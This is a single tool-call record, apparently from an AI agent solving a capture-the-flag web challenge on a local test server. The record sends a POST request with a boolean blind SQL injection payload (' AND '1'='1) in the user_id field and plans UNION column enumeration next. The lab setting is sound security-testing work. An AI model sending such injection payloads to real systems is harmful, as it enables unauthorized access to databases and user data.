# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 改用布尔盲注验证注入点是否可区分真假条件

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 对比true/false条件响应差异确认盲注可行性","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"flag","method":"POST","post-params":"username=test\u0026user_id=10032' AND '1'='1\u0026password=test","redirect-times":0,"regexp-match":"(flag\\{|Welcome|dashboard|error|SQL)","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32804/password/test"},"human_readable_thought":"改用布尔盲注验证注入点是否可区分真假条件","identifier":"sqli_blind_true_false_test","next_movements":[{"id":"sqli_union_column_enum","op":"doing"}]}
```

